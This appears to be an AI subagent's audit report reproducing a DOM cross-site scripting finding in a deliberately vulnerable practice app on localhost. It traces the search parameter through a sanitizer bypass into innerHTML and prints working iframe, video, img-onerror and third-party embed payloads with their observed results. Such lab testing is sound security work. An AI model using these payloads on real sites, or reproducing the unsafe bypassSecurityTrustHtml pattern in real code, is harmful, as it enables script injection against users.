# H5 Audit — Independent reproduction

**Hypothesis:** Same search DOM sink accepts a richer bonus XSS payload (iframe/media) beyond a simple script alert.  
**Class:** `xssBonusChallenge`  
**Location:** `GET /#/search?q=` (frontend `search-result.component.ts` → `[innerHTML]` on `#searchValue`)  
**Auditor method:** Independent Playwright session; custom markers only (no verifier evidence consulted).  
**Target:** `http://localhost:3000`  
**Verdict:** **audited-confirmed**

## Sink (source read, independent)

`frontend/src/app/search-result/search-result.component.ts` — `filterTable()`:

- Reads `route.snapshot.queryParams.q`
- Assigns `this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)`
- Template binds `#searchValue` with `[innerHTML]="searchValue"`

Angular’s default sanitizer is bypassed, so arbitrary HTML from `q` becomes live DOM under the search heading.

## Independent success criteria

1. Craft **auditor-owned** iframe / media HTML (unique `id` / `data-audit` markers), not a copy of any prior evidence payload.
2. Navigate to `/#/search?q=<payload>` with a real browser (SPA must run).
3. Confirm the payload is a **real DOM node** under `#searchValue` (tag, attributes, parent id).
4. Optionally show script execution still works on the same sink (`img`/`onerror`).

## Tests executed (headless Chromium via Playwright)

Executable:  
`/Users/shey/Library/Caches/ms-playwright/chromium_headless_shell-1234/chrome-headless-shell-mac-arm64/chrome-headless-shell`

### Test 1 — custom iframe

**Payload:**
```html
<iframe id="audit-h5-iframe" data-audit="H5_INDEPENDENT_IFRAME" src="about:blank" width="180" height="90" title="AUDIT_H5_IFRAME"></iframe>
```

**URL:** `http://localhost:3000/#/search?q=` + URL-encoded payload

**Observed:**
| Check | Result |
|--------|--------|
| `#searchValue` present | yes |
| `#searchValue` innerHTML | full iframe markup preserved |
| `#audit-h5-iframe` in DOM | yes, `tagName=IFRAME` |
| parent of iframe | `searchValue` |
| `data-audit` | `H5_INDEPENDENT_IFRAME` |
| `title` | `AUDIT_H5_IFRAME` |
| `src` | `about:blank` |

### Test 2 — media (`<video>`)

**Payload:**
```html
<video id="audit-h5-video" data-audit="H5_INDEPENDENT_MEDIA" controls width="200" height="100"><source src="about:blank" type="video/mp4"></video>
```

**Observed:**
| Check | Result |
|--------|--------|
| `#audit-h5-video` in DOM | yes, `tagName=VIDEO` |
| parent | `searchValue` |
| `data-audit` | `H5_INDEPENDENT_MEDIA` |
| host innerHTML | video + source markup intact |

### Test 3 — executable XSS on same sink (`img` + `onerror`)

**Payload:**
```html
<img id="audit-h5-img" data-audit="H5_ONERROR" src=x onerror="window.__AUDIT_H5_XSS='fired'">
```

**Observed:**
- `#audit-h5-img` under `#searchValue`
- `window.__AUDIT_H5_XSS === "fired"` after load → **JS executed**

### Test 4 — third-party media embed (bonus-style iframe, auditor-chosen track)

**Payload (own track id / color, not the app’s default challenge string):**
```html
<iframe id="audit-h5-embed" width="320" height="180" frameborder="0" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/293&color=%2300ff00"></iframe>
```

**Observed:**
- `#audit-h5-embed` under `#searchValue`
- `src` preserved as SoundCloud player URL
- `width=320`, `allow=autoplay`

Screenshot of embed case: `evidence/H5-audit-screenshot.png`

## Challenge API note

`GET /api/Challenges/` reports `xssBonusChallenge` (`Bonus Payload`) as `solved: true` at audit time (consistent with this sink accepting rich iframe media embeds; prior campaign activity may have already flagged it). Independent DOM proof above does not depend on challenge scoring.

## Conclusion

The search `q` → `bypassSecurityTrustHtml` → `#searchValue [innerHTML]` sink accepts **richer-than-script** payloads: real **iframe** nodes, **video** media nodes, third-party **media embeds**, and still runs event-handler XSS. Finding **reproduced independently**; original `confirmed` verdict holds.

```
audit_status: audited-confirmed
method: independent-subagent
```
